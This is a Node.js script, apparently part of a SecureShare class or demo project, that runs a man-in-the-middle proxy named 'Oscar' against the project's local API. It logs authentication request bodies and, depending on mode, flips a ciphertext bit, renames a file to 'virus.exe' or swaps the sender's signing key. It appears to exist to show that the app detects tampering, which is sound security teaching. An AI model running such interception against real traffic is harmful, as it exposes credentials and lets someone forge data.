// "Oscar": a man-in-the-middle proxy between the client and the SecureShare API.
// Live browser demo:  node attacks/proxy.mjs <mode>
//   then set VITE_API_URL=http://localhost:5050/api in frontend/.env and restart Vite.
//   modes: watch | flip-ciphertext | rename-file | fake-sender-key
import http from 'node:http';
import nodeCrypto from 'node:crypto';
import { pathToFileURL } from 'node:url';

export async function startProxy(target, hooks = {}, port = 0) {
  const server = http.createServer(async (req, res) => {
    try {
      const chunks = [];
      for await (const c of req) chunks.push(c);
      let body = Buffer.concat(chunks);
      if (hooks.request) body = (await hooks.request(req, body)) ?? body;
      const headers = { ...req.headers };
      for (const h of ['host', 'connection', 'content-length', 'accept-encoding', 'if-none-match']) delete headers[h];
      const upstream = await fetch(target + req.url, {
        method: req.method, headers,
        body: ['GET', 'HEAD', 'OPTIONS'].includes(req.method) ? undefined : body,
      });
      let out = Buffer.from(await upstream.arrayBuffer());
      if (hooks.response && upstream.ok && req.method !== 'OPTIONS') out = (await hooks.response(req, out)) ?? out;
      const outHeaders = Object.fromEntries(upstream.headers);
      for (const h of ['content-length', 'content-encoding', 'transfer-encoding', 'connection', 'etag']) delete outHeaders[h];
      res.writeHead(upstream.status, outHeaders);
      res.end(out);
    } catch (error) {
      res.writeHead(502);
      res.end(String(error.message));
    }
  });
  await new Promise((resolve) => server.listen(port, '127.0.0.1', resolve));
  return { url: `http://127.0.0.1:${server.address().port}`, close: () => server.close() };
}

const editJson = (body, edit) => {
  const data = JSON.parse(body);
  edit(data);
  return Buffer.from(JSON.stringify(data));
};

if (import.meta.url === pathToFileURL(process.argv[1] || '').href) {
  const mode = process.argv[2] || 'watch';
  const fakeKey = nodeCrypto.generateKeyPairSync('rsa', { modulusLength: 3072 })
    .publicKey.export({ type: 'spki', format: 'der' }).toString('base64');
  const isDetails = (url) => /\/files\/[a-f0-9]{24}$/.test(url);
  await startProxy(process.env.API_ORIGIN || 'http://127.0.0.1:5000', {
    request(req, body) {
      console.log(`[Oscar sees] ${req.method} ${req.url} (${body.length} bytes)`);
      if (req.url.startsWith('/api/auth/') && body.length) console.log('             ', body.toString().slice(0, 160));
    },
    response(req, body) {
      if (mode === 'flip-ciphertext' && req.url.endsWith('/ciphertext')) {
        body[0] ^= 1; console.log('[Oscar] flipped one bit of the encrypted file'); return body;
      }
      if (mode === 'rename-file' && isDetails(req.url)) {
        console.log('[Oscar] renamed the file');
        return editJson(body, ({ file }) => { file.originalName = file.manifest.originalName = 'virus.exe'; });
      }
      if (mode === 'fake-sender-key' && isDetails(req.url)) {
        console.log("[Oscar] replaced the sender's signing public key");
        return editJson(body, ({ file }) => { file.owner.signingPublicKey = fakeKey; });
      }
    },
  }, 5050);
  console.log(`Oscar listening on http://localhost:5050 (mode: ${mode})`);
}
